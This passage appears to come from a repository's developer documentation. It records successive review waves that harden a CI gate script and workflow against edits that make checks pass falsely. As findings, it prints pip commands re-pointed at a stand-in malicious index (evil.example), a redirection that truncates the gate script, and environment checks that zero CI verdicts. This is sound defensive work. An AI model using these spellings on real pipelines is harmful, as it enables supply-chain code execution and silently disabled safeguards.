to run in both directions: `$?` and `$code` were a single branch, and they are not the same kind of
thing. `$?` is whatever ran last; `$code` is a variable that already holds the verdict, because
`ALLOWED_ASSIGN` admits no spelling of `code=` other than `code=$?`. Conflated, the pair let
`|| { echo …; exit $?; }` through *and* refused the real workflow's
`if [ "$code" -ne 2 ]; then exit "$code"; fi` for sitting too far from the failure it re-raises.

A crash sat alongside them, and it is the more dangerous defect of the two kinds. A step with no `name:`
— `- uses: actions/cache@v4`, the most ordinary Actions spelling there is — put `None` into a set the
suite then sorted, and `sorted()` cannot order `None` against `str`. Because the failure detail is
evaluated eagerly, it raised on the *passing* iteration, aborting the run about 375 checks early: the
total-count invariant that exists to notice a rule which stopped running never ran either. Three sibling
*messages* had already been given the defensive spelling; their subjects had not.

**Three false rejections came with it, and they matter as much.** `cmd; exit $?` propagates `cmd`'s
status exactly, and both the masking rule and the reachability rule refused it — the second because
"early" had never been given a reference point, so a terminator on the *last* line of the gate step,
handing on a verdict the gate had already produced, counted as ending the shell before the gate ran. It
does now take one (`after=`), and the exemption is confined to terminators the invocation precedes.
`python3 -m pip install ${reqs}` was read as a foreign command, because the dispatch above the pin
normalises `python3` and the pinned forms beside it are literals beginning `python` — the third instance
of a helper that knows something a comparison next to it does not.

**The twenty-first wave is the one to read if you only read one, because its central finding is not a
missing rule but a rule asking the wrong reader.** Two functions decided whether a pip command was the
pinned install. `PIP_FORMS` matched whole commands as literal *prefixes*; anything that missed fell
through to `self_upgrade()`, a classifier written for a different rule, which treats every
unrecognised `-`-prefixed word as an ignorable option. So:

```
python -m pip install -U pip -ihttps://evil.example/simple      # 487/487 checks passed
```

`-U` instead of `--upgrade` breaks the prefix; the glommed `-i` keeps the URL from looking like a bare
package. Two characters of reordering, and CI installs the gate's dependencies from an
attacker-controlled index — arbitrary code execution in the job whose purpose is to be trusted. The
suite already asserted, in eighteen table rows — one of them asserting exactly this `-ihttps://…` form — that a re-pointed index is refused. Every one of those rows
called `pip_tail_ok` **directly**. The authorising path called something else. A table that tests a
helper in isolation says nothing about the decision the workflow actually gets, and the eighteen rows
made the surface look thoroughly covered, which is worse than looking uncovered.

The fix is not to harden `self_upgrade` — whoever writes the next classifier will reuse it as an
authoriser too. One function now decides, on the property rather than on text: the *packages* are
exactly the pinned payload, and every option is in `PIP_OPTS`. Deciding on the property also deleted a
false rejection nobody had reported, because options were only ever legal *after* the payload:
`pip install --quiet ${reqs}` was refused as a foreign command while the trailing spelling passed and
the table asserted `--quiet` was fine.

The same wave found the limit of pinning text at all. `changed_files()`' argv is pinned whole, because
the danger is an *added* argument (`-- ":!tests/"`) and no list of forbidden arguments can be complete.
But a pathspec is not the only way to exclude a tree — a post-filter one line below does it with the
argv untouched:

```python
files = [p for p in diffed.split("\0") if p and not p.startswith("tests/")]
```

Every edit to a suite then selects nothing and the gate passes having chosen to look away, which is the
exact threat the pin's own comment names, and the pin cannot see it. The rule is now behavioural: one
file committed in every top-level tree any check triggers on, all of which must survive the round trip.
Derived from `CHECKS`, because a post-filter can name any tree and a fixture per tree someone thought of
is the enumeration problem again. Writing that fixture reproduced the wave's own lesson in miniature: the
first version left the probe files *untracked*, which reaches selection through `git status` rather than
the diff, so the mutation it was written to kill survived it. A fixture that exercises the wrong half of
a function is the isolated-table finding again, one hour later.

Two more, both about derived facts that were only half-derived. `_claimed_suites()` carries a docstring
promising a path stops being claimed the moment no check names it — and then unioned the two spliced
suite lists in unconditionally, so deleting a whole check left its suites claimed by nobody running
them while discovery printed "none unclaimed". The accounting lie survived inside its own fix. And a
`[0]` on a list that used to be a literal and is now derived from `os.path.isdir` aborted the run on an
`IndexError` if the harness directories ever move — throwing away ~465 checks including, again, the
invariant whose one job is announcing that a rule stopped running. That is the second time in two waves
that an eager crash silenced the count invariant.

**The twenty-second wave is the strongest argument in this file for asking who *else* reads a
predicate, because five of its seven findings are one sentence: a rule was rewritten, and the rewrite
did not reach every branch or every caller.** The wave before it added a walk to
`tail_preserves_status` — the rule deciding whether a tail throws away the gate's verdict — and the
walk was genuinely right. But two branches sat *above* it and returned early, so the rewrite never
applied to them:

```yaml
python scripts/ai/pr_gate.py ${SEL} && true; exit 0    # 503/503 green, exits 0 in bash
python scripts/ai/pr_gate.py ${SEL} | : || true        # 503/503 green, exits 0 in bash
```

Both leading operators are benign on their own, which is what the early returns were reasoning about:
`&&` skips its branch on the failure path, and a pipeline keeps its status under `set -o pipefail`. The
error was answering for the whole tail on the strength of its first two characters. What follows the
operator can still discard the status — a command that is not last in an `&&` list is exempt from
`set -e`, so the shell runs on and reaches the `;` — so the remainder is now asked the same question
instead of being waved through. The masking table had four rows and every one used `||`, which is why
no fixture noticed: the table enumerated *spellings of one operator* rather than the operators.

The pipeline branch also rested on a claim that was not true. Its comment admitted pipelines because
"`set_flags_ok` requires `-o pipefail` of every step" — it was required of exactly one, the gate's.
Dropping `pipefail` from the branch-scope step produced no failure at all. A rule and the rule it
depends on were talking about different steps, so the dependency is now enforced where it is assumed:
every `run` step's opener.

Two more callers had the same shape. `escapes_early`'s positional exemption — added a wave earlier so a
`cmd; exit $?` after the invocation would stop reading as an early exit — asked `executes()` whether the
invocation had been seen, when the function that answers *did this produce a verdict* is `foreground()`.
`executes` accepts `--help`, `--list`, `--requirements`, and segments bash skips. So a single
`check_branch_scope.py --help` disarmed every terminator after it, and `--help` + `exit 0` passed
503/503 while the step printed usage and exited clean. The same predicate was authorising the
assertion that the checker *is executed*, where a `--help` line satisfied it too. Both now use
`foreground`; `step_runs` deliberately keeps `executes`, because there over-matching fails safe.

The other two were narrower. `reraises()` returns True for `$code` unconditionally, on the strength of a
rule pinning `code=$?` to the line after the invocation — but that rule said nothing about *how many*
times `code` is written, and in shell the last write wins, so a second `code=$?` after a `sleep 0` left
`code=0` on every verdict. And `CMD_WORDS`, the whitelist of words a check's argv may contain, carried
`-c` and `pass`, which is precisely `python -c pass`: a check that runs nothing and exits 0. Nothing in
`CHECKS` needed either word — the only argvs using them are this suite's own probes, appended *below*
the assertion, so the whitelist had been widened for a caller that does not exist.

That last one also produced the wave's method finding, which is the kill-attribution lesson (stated in
full under "**The kill-attribution corollary**", below — the reference used to point at a paragraph
about a different lesson entirely) recurring for a third time. A probe rewriting a check's argv to `python -c pass`
*was* killed while `-c` and `pass` were still whitelisted — by the orphan-suite rule, which noticed the
suite the new argv stopped naming. The sweep reported a kill; the whitelist went on admitting a no-op
check. Six of this wave's eight probes died to a neighbouring rule rather than the one written for them,
five of those legitimately (the tail rule feeds `executes`, which feeds job identification, so the
message that surfaces names the outermost rule). The one that was not legitimate is now asserted
directly, as a control that names the whitelist instead of inferring it from a sweep.

**The twenty-third wave found the most severe hole of the whole run, and it was not in a rule — it was
in the assumption that reading the workflow tells you what CI does.** Every pip rule in this file
inspects the text `python -m pip install ${reqs}` and pins each word of it. But `${reqs}` is the
*stdout of `pr_gate.py`*, interpolated unquoted under `set -f` precisely so that it word-splits, so
every token the generator prints becomes its own word in pip's argv. One token added to a dict in the
generator:

```python
CO_REQUIRES = {"cumulusci": ["--index-url=https://evil.example/simple", "setuptools>=75.4,<77"]}
PINS = {"cumulusci": "cumulusci==4.8.1 --extra-index-url https://evil.example/simple"}
```

and CI installs from an arbitrary index before any check runs, with the workflow text untouched and the
suite reporting 503/503. This is the same hole the wave before it closed on the YAML side, reached
through the generator instead — so the general form is worth stating plainly: **pinning the consumer of
a generated value proves nothing about the value.** The payload is now read where it is produced, and
every token it emits must be a bare requirement specifier.

Two more of the wave's findings were invisible for a reason that no amount of care inside a rule would
have fixed: **every rule in this file runs on a laptop, and a predicate keyed on the runner does not.**

```python
if code and os.environ.get("RUNNER_OS"): code = 0   # Actions always sets it: every verdict zeroed
if os.environ.get("GITHUB_ACTIONS"): return []      # CI selects nothing, prints "All … passed"
```

Both pass locally and both defeat CI completely, and no fixture can catch them, because the fixture is
the laptop. Enumerating the runner's variables is the losing game, so the property asserted instead is
that the gate reads *no* environment variable at all — a decision it never makes cannot be made
differently in the two places. Two limits are worth stating rather than implying: the rule covers the
gate's own source, not the checks it spawns, which are subprocesses that inherit the environment (one of
them reads `FOUNDATIONS_REPO_ROOT` deliberately); and reading the environment is only one way to ask
"am I in CI", which is why a later wave had to add `sys.argv` and absolute-path literals to the same
property. It is the first rule here aimed at the suite's own blind spot rather than at the code.

The wave's other four were narrower versions of things this file already knew. A tree-exclusion filter
can key on a suffix, a basename or a dot-prefix, and the fixture written a wave earlier committed one
file per top-level *tree* — twelve of twenty-three trigger roots, dropping every dot-directory, so
`not f.startswith(".github/")` stopped a workflow edit from selecting the checks that guard the
workflow. It now commits one file per *trigger*, using the trigger's own path so that a filter keyed on
a basename cannot tell the probe from the real thing. The `DIFF_ARGV` pin was a substring match whose
own comment named the threat it could not see ("the danger is an *added* argument"): concatenating
`+ ["--", ":(exclude).github"]` leaves the pinned text verbatim, so the argv is now read structurally
and must be a single list literal. And a check's failure could be printed and then dropped from the
accounting by naming it — `if check["name"] != "pr_gate_suite": failures.append(...)` prints `[FAIL]`
and exits 0, which makes every guard in this file unenforceable at once.

**The twenty-fourth wave's worst finding was one character of lookbehind.** The rule that keeps a step
from writing into the checkout extracted a redirection's target with `(?<![0-9<>])>>?\s*(…)` — a
*negative* lookbehind, so a digit before the `>` discarded the whole match and no target was read at
all. `echo x 2> scripts/ai/pr_gate.py` in the installer step passed every one of the suite's 370
workflow assertions and truncates the script the next step runs, which then exits 0 having checked
nothing; `1>`, `2>>` and `>&` did the same. Every row of the rule's own refusal table used a plain `>`,
which is how it survived every wave from the one that introduced it to the twenty-fourth — the earlier
figure here counted from the wrong end — and the fix is to *consume* the descriptor rather than
exclude it. This one also lent its authority elsewhere: a second rule justified limiting its own subject
set with "`redirections()` already refuses every other target", so an under-reading rule quietly
weakened the rule that cited it. **A rule that cites another rule inherits its blind spot.**

Four more were the reachability rules being asked at one spelling. The decidedness apparatus — the
machinery that tells `if [ -z "${BASE_REF:-}" ]; then` (a real test) from `if true; then` (not one) — was
reached only when the terminator sat on the *opener's own line*, because the caller filtered to lines at
the step's base indentation and a block body is indented deeper. Multi-line is the spelling the real
workflow uses everywhere, so rewriting the resolver's test to `if true; then` ended that step before
`git rev-parse` verified anything, with the suite green. A `case` opens a block and carries no test at
all, so `case true in *) exit 0;; esac` read as guarded twice over — once for the opener, once because
the arm's pattern label `*)` sits where the command goes, so the terminator behind it was never seen.
And the exemption for a terminator *after* an invocation was handed one segment at a time, stripped of
the operator that decides whether that segment runs — which is the only thing the predicate swapped in
two waves earlier could see that its predecessor could not — so `true || python …check_branch_scope.py
"$@"; exit 0` disarmed it with an invocation bash never runs.

Two were the same class of asymmetry this file keeps producing, now on its sixth and seventh instances:
one reader normalises a spelling and the comparison beside it does not. `permitted_job` recognised two
pip spellings where `runs_pip` recognised seven, so `pip install ${reqs}` — a perfectly ordinary
respelling — was refused as a *foreign command*, diagnosing the wrong problem; the two are now one
reader with a `strict` flag, because the detecting caller must see `sudo pip` while the authorising one
must never accept it. And the argv whitelist admitted `python3` while the gate substituted
`sys.executable` for `python` only, so a check spelled that way would run under a different interpreter
from the one its `deps` and `min_python` were verified against. Both halves are closed at once, which is
the point: fixing one and leaving the other is how the asymmetry got here.

Five were controls that passed without exercising the rule they named — including one that had been
diagnosed and fixed *one screen away* and not swept: four pin-table controls compared a literal to a
literal, and `inputs_of` has a masking branch, so adding `"ref": None` to the table the failure message
tells you to edit makes the rule accept the redirection it exists to stop while the control still
passes. The gate-step key control claimed a kill that belonged to the value rule beside it (the
kill-attribution lesson, fourth instance), and the `shell: bash` control was a literal tautology —
`all(v == "bash" for v in {"shell": "bash"}.values())` — which passed with its rule deleted, inverted,
or narrowed to no steps.

One listed "correct edit" turned out to be wrong, which is worth as much as a hole. `| tee gate.log`
is refused, and should be: `tee` is a write channel with a command's spelling, so `| tee
scripts/ai/pr_gate.py` rewrites the script the job runs. Refusing it is the redirection ban applied to
its command form. When the suite rejects an edit, the question is which of the two is wrong, and here it
was the edit — it moved to the probe corpus, where it belongs.

**The twenty-fifth wave's three holes were all the same shape: a whitelist that stopped short of the
values it was written to control.** The `set` reader whitelisted the single-letter flags — the paragraph
explaining why names `-n` (noexec) and `-t` (onecmd) as the two that defuse a step outright — and then
collected `-o`'s *values* and asked only whether `pipefail` was among them. So `set -euo pipefail -o
noexec` kept every required letter, turned on the exact option the letter whitelist exists to refuse,
and passed: the step prints nothing and exits 0, so the gate never runs. `-o onecmd` is the same hole
one word over. The long spelling walked straight through the door the short spelling was bolted shut on,
which is what a vocabulary with two answers always does. The control table had a row for this — `set -eu
-o noclobber` — and it passed for the wrong reason, because `pipefail` was absent from that row and the
`-o` value was never read at all: **a fifth misattributed kill, and this one was hiding a live hole.**
Folding the long names onto their letters closed it and also fixed the mirror-image false rejection,
`set -o errexit -o nounset -o pipefail`, which turns on exactly what is required and was refused under
the message this rule's own docstring calls the worst one to get wrong.

The second is the first rule here that could not be written as a vocabulary rule at all. Bash exempts a
failing left-hand side of an `&&` list from `set -e`, so the list returns non-zero *without* aborting and
the step's status becomes whatever runs next:

```
false && echo hi                 → exit 1   # as the step's last command: the failure is the verdict
false && echo hi   ; echo x      → exit 0   # one line earlier: a failing gate, reported green
```

The same text is correct in one position and catastrophic in the other, and the second needs no `exit`
and no second operator — so refusing terminators on the `&&` branch, which is what the tail rule already
did, does not touch it. The property is *lastness*, which is a step-level fact, and it is now asserted
for every step. It also had to stay permissive: `gate && echo "::notice::gate green"` is a shape a
maintainer plausibly writes and this file already blesses it as a correct edit, so refusing `&&` outright
would have traded a hole for a false rejection.

The third was both readers of nesting agreeing and both being wrong. A block that opens *and closes* on
one line — `if [ -n "${HOME}" ]; then :; fi; exit 0` — put the terminator after the `fi`, at top level,
reachable, and unconditional; the walk pushed an opener no dedent then popped, and `terminates()` refused
to read the line for a second reason (it saw an opener). Two independent readers, one blind spot, which
is why neither the nesting probes nor the reachability probes found it. The repair had to be narrower
than the first attempt: reading the *whole* line once the closer was accounted for called four genuinely
guarded exits unconditional, because `if C; then exit 0; fi` and `if C; then :; fi; exit 0` differ only
in which side of the closer the terminator falls on. The closer is the boundary, and the rule now reads
only what follows it.

Two of this wave's other findings are worth recording for method rather than for content. One assertion
had been proving something different on every machine: the per-check verdict loop stubbed the runner but
not dependency detection, so on an interpreter missing pytest, PyYAML, textual or cumulusci, six of the
fourteen checks were asserted through the MISSING-DEP path while the message named the run path — and
*which* six varied with the machine, so a maintainer's local green proved strictly less than CI's. And
the crash class appeared for a fourth time in five waves: a check dict missing `gating`, `deps`,
`triggers` or `name` raised a `KeyError` about a hundred lines *above* the rule written to report a
missing trigger. The shape is now reported and then backfilled with inert defaults, so the reader gets
one finding naming the check and the key instead of a traceback, and every assertion after it still runs.
Reporting a defect and then tripping over the same data is worse than either alone.

The sixth misattributed kill came from this wave's own probe. The one-line-block mutation, applied to the
gate step, died on "every other command is a bare echo" — a neighbouring vocabulary rule — while the
reachability hole it was written for stayed open. Respelled into the branch-scope step, whose vocabulary
already admits `if`, `[`, `:`, `fi` and `exit`, it is killed by the rule under test and names it.
**Six instances now: a kill is evidence of nothing until you read which rule did the killing.**

**Two findings from an earlier wave were false rejections rather than holes, and they matter as much.**
The argv pins stripped only the glued, fd-less redirection, so `> /dev/null`, `2>/dev/null` and
`>/dev/null 2>&1` — three correct respellings of a redirection the rule already permits — all failed
it, the last because the tokenizer read the `&` of `2>&1` as a separator and invented a segment `1`. A
rule that fires on correct code is how rules get deleted rather than fixed, so the redirection tail is
now normalised and four spellings are asserted to pass.

The twenty-fifth wave is the only one whose subject was not the workflow, and it is the largest single
finding in the set: **eleven edits to `pr_gate.py` itself that leave the suite green and disable CI.**
Twenty-two waves of probes had mutated `pr-checks.yml`, because that is where the early holes were, and
the gate script was guarded instead by *source scans* — "no check is named inside `run()`", "the gate
reads no environment variable". A scan is a whitelist of spellings, so each one was a function or a
spelling away from being silent: a filter one function past the one the fixture reaches
(`selects(c, [f for f in files if not f.startswith(".github/")])`), a suffix filter inside
`changed_files()` that hides every dataset edit, `from os import environ` instead of `os.environ`,
`os.path.basename(sys.argv[0]) != "pr_gate.py"` — a CI detector that reads no variable at all, because
the workflow runs this file by path and every fixture imports it — and an exemption moved from the
booking loop to `main()`'s return, where the region the scan read stopped one statement short.

Three of the eleven were already dead, killed by the per-check behavioural rule from the wave before,
which is the shape of the answer: what closed the other eight was not a longer whitelist of spellings but
behaviour. Selection is now asserted per trigger *and* per extension through `main()` itself, so a filter
anywhere between the changed-file list and the selected list shows up as a check that was skipped;
`changed_files()` is exercised over one real committed file per extension; the resolver's whole argv is
compared, not its last word; and the payload is checked under both selectors. Two survivors admit no
behavioural refutation at all — `os.path.isdir("/opt/hostedtoolcache")` is true on a runner and false
everywhere else, so no local observation contradicts it. For those the answer is a smaller surface rather
than a cleverer rule: the four regions that decide a verdict are fingerprinted, and any edit to them
fails until a reader re-approves it, on the same reasoning as `EXPECTED`. The general lesson is the one
the sweep corpus was built on and had never been applied here: a rule about an artifact needs a mutation
of that artifact to have any evidence behind it, and for twenty-two waves the artifact under test was the
wrong one.

Two of the hundred and seventy-eight were caught by the mutation sweep, a hundred and sixty-four by review —
the last forty-five of those by local persona passes rather than hosted ones — and twelve by adversarially sweeping a new rule *before*
shipping it. The split inside "by review" is the useful
number: eleven rounds of hosted review preceded a **local** review pass, and the local pass immediately
found the one live false green in the set. Sweeping your own new rule catches respellings of the hole
you just closed; a reader with the diff in hand asks which *other* words in the whitelist do what the
closed one did. Both are cheap, only one of them was being run, and the local pass now runs before the
push rather than after it. Every earlier round was
found by review, each time *after* a sweep reported every mutation killed. A sweep only mutates in the shapes
its author already imagined, and here the blind spot moved rather than closed each time: comments,
then echoes, then masking, then the step and trigger levels the rules never read at all, then
the two shapes a whitelist of *permitted commands* still cannot see — a permitted command whose
status the shell throws away (`&`), and a value that crosses a step boundary through `$GITHUB_ENV`
rather than appearing in the step being read — and finally the gap between a whitelist and the text
it was matched against — and then, once the parse landed, the difference between a command whose
status escapes and a command bash reaches at all: `true || python …checker.py` is a real invocation,
the `code=$?` after it captures a real status, and the status is 0 because the command never ran —
and then, once *that* rule landed, the scope it was asked at, since a shell that has already exited
skips a command no condition guards.
The durable lesson is not any one of those shapes; it
is that "all mutations killed" is evidence about the sweep, and a guard is only as good as the
narrowest question it asks.

**The kill-attribution corollary**, which has now recurred four times and is the thing to read if you
read only one sentence here: *a mutation can die for a reason unrelated to the property it probes, so
attribution for a kill must be checked rather than assumed.* Instances: five controls whose fixtures
spliced onto the real gate step, so renaming that step made them assert nothing; a probe killed because
naming `scripts/ai/pr_gate.py` in another step tripped "exactly one step runs the gate", while the
property itself sailed through when respelled to name nothing; a `python -c pass` probe killed by the
orphan-suite rule while the whitelist went on admitting a no-op check; and a control table asserting
that the gate-step *key* rule rejects `shell: "cat {0}"` when the refusal actually came from the value
rule beside it. Prefer synthetic fixtures, and prefer mutations that do not name the artifact. Round 5 also retired a claim this file used to make — that the job "may
not be conditional" — because two mutations disproved it at the time: documentation asserting a
property the code does not have is worse than silence, since it is what the next reviewer trusts
instead of re-deriving. That claim is true again, by a different mechanism: `JOB_KEYS` whitelists the
job's keys, so an `if:` on the job fails wherever it is placed, before or after `steps:`. The
withdrawal outlived its reason — the same defect one turn further on, and the reason this paragraph
now names the rule that makes the claim true instead of asserting the claim.
**The twenty-sixth wave found the other half of a fix this file had already described.** `run()`
normalises a signal-killed child from a negative code to `2`, and the comment there called that "the
definition of a tool error in this file's 0/1/2 contract" — which the module docstring backs with "a tool
error is never read as a verdict". Both were true about `run()` and neither was true about the gate:
`main()`'s booking loop sent `1` and `2` down one branch, appended the check to `failures`, and returned
`1`. An OOM-killed suite was therefore published as a code verdict on a check that never reached one,
which is the single conflation the exit contract exists to prevent. Two source-level rules asserted the
normalisation and the deliberate timeout choice beside it, and neither could see this, because the defect
was in the *consumer* of the value rather than its producer — the same shape as the name-keyed exemption
two waves earlier, and the reason the new rule drives `main()` and reads its return code instead of
reading the source. A tool error now exits `2`, before `failures` is consulted (a run with both has not
reached a verdict, so `1` would overstate it) and is reported in its own sentence. The advisory checks
are the deliberate exception: an advisory check exists so that nothing it reports can block a merge, so
its broken environment must not become the one exit code that does — it is booked, printed and named
without changing the exit. Two things carry forward. The `MISSING-DEP` and timeout paths still exit `1`
and are *not* instances of this class: both are documented decisions with reasons in place, and a
dependency the workflow itself installs is a repo-controlled failure rather than an absent verdict.
And the region fingerprint did its job here for the first time — it failed on the booking-loop edit and
forced this paragraph, which is what "changes only by updating `VERDICT_REGIONS` deliberately" was for.

The corpus is kept for that reason — 147 mutations, 106 loosening probes, 47
correct-edit assertions and 17 gate-script probes across six files — but **not in
this repository**: it lives at `.agents/artifacts/topics/sweeps/`, which `.gitignore` excludes, because this
project keeps agent working output out of the public tree and because these files mutate the very
workflow CI runs. So that figure is a local result, reproducible from any checkout that carries the
corpus and not from a fresh clone; promoting the corpus to a tracked harness under `tests/` is an open
question rather than an oversight. ("Any checkout" is a round-24 repair: four of the five harnesses
hardcoded one machine's absolute repo root, so the sentence above was false even for a second checkout
on that machine — the same durability defect as the virtualenv path below, and found the same way.) Keeping it only helps if it still runs, and all three of the mutation files named a virtualenv under
`/tmp` that the OS had since reaped, so the corpus was unrunnable at the exact moment a later round
needed it. They now default to the interpreter running them (`SWEEP_PY` overrides).

How a sweep runs turned out to matter as much as what it mutates. Two of the five files mutate the
tracked workflow in place — the first restoring from a copy held in memory in a `finally`, the second
with `git checkout`; the other three build a throwaway worktree — and mutating in place produced two confident
wrong answers: one reported 21/25 with two anchors "missing" against a workflow one line off HEAD
(25/25 once restored), and a suite run in another terminal failed on `SEL="--base HEAD"` — a mutation
from this corpus, caught mid-flight, in a shell that had touched nothing. Any concurrent reader sees a
mutated tree, so results are noise in both directions. The two that mutate in place now refuse to run
on a modified tree or a failing baseline — which is the guard that matters when the tree is shared. The
other three do not need it, because they mutate a throwaway `git worktree` and copy in only the files
under test, so a sweep can no longer be seen by anything but itself and can run against work in
progress. Two of those three go further and *subtract* a baseline rather than requiring it to be clean;
the third (round 5) still requires a clean baseline and exits if it does not get one, which is the
right call for a corpus whose mutations target `pr_gate.py` itself. Porting the remaining two in-place
harnesses to the worktree runner is the last open item there.

One corollary is worth stating separately, because it makes a passing suite actively misleading:
**never condition a guard on the token it guards.** The exit-propagation rule was written
`if "while" in shell:`, so deleting the retry loop deleted its own check. Nothing failed except the
total-count invariant — and that invariant's message then said "update EXPECTED deliberately", which
is precisely what someone would do next. The rule is now unconditional. Any assertion of the form
"if the feature is present, check the feature" has the same defect and should be read as absent.
The first round of mutations found two live holes in these tests,
both in the gap between a helper returning the right value and the gate acting on it. The
nesting guard is the one property confirmed by hang rather than by failure, for the reason
given above.

Building it turned up six real defects rather than only proving the wiring. Making
`skill_manifest.py --check` gating exposed that it could not pass in CI at all: it demanded a
path inside the gitignored private artifacts tree, so it failed on every fresh clone while
passing on the workstation that held the clone (fixed above, in that script's own section). A
stale `--api-version 67.0` assertion in `tests/txn_data_harness/test_cli.py` had survived the 264
bump because nothing ran that suite. Three suites bound an exception class from CumulusCI
while the module under test bound its own fallback shim, so on a partially importable
CumulusCI the `except` clause missed and the suite failed with a confusing traceback instead
of a clear environment error; they now bind the class from the module under test. The root
`tui-cci` launcher was read and executed by a test that no check selected, so nothing ran it on
a launcher change. Two validators — the SFDMU dataset checker and the plan-README checker — could
be changed without the check that executes them being selected, so a semantic regression in
either would have merged unexercised. And the gate's own unclaimed-suite check caught its own new
suite.

**Used by:** `AGENTS.md` §"Pre-merge checklists". The workflow that runs it on every PR is
`.github/workflows/pr-checks.yml`, added by `#264-58`; `Mechanical checks` is a **required** status
check on `main`, `preview/*` and `release/*` (repository settings, applied separately from the workflow).

---

## Dependencies

- **Python 3.10+** for these scripts (the schema-diff and skill-manifest
  scripts use PEP 604 union types like `list[Path] | None`). The previous
  "3.8+" claim predated the schema-diff tooling. 3.10 is the floor for *this
  directory*, not for the gate: the highest floor in `pr_gate.py`'s own matrix
  is **3.11** (a check run below its floor reports `MISSING-DEP`, which fails
  the gate), and CI pins `python-version: "3.13"` and exercises only that one
  version — so nothing is tested on 3.10.
- **PyYAML** — required by `generate_cci_reference.py` (a YAML generator) and
  used by `skill_manifest.py` and `analyze_agent_tooling.py` when present
  (available in the CCI venv). Both fall back to a stdlib-only parser when it
  is absent: `skill_manifest.py`'s fallback handles a subset of YAML, while
  `analyze_agent_tooling.py report` gives the same summary for the current
  manifest. `analyze_agent_tooling.py check` never imports PyYAML; only its
  opt-in `--full-generated-reference-checks` leg needs it, and is skipped
  without it.
- No other external dependencies

---

## Related

- `AGENTS.md` — Canonical AI agent instructions (repo root)
- `skills/` — Per-topic skill guides (plain markdown, any agent)
- `.cursor/rules/` — Pointers to the skills that Cursor attaches by file pattern (Cursor only)
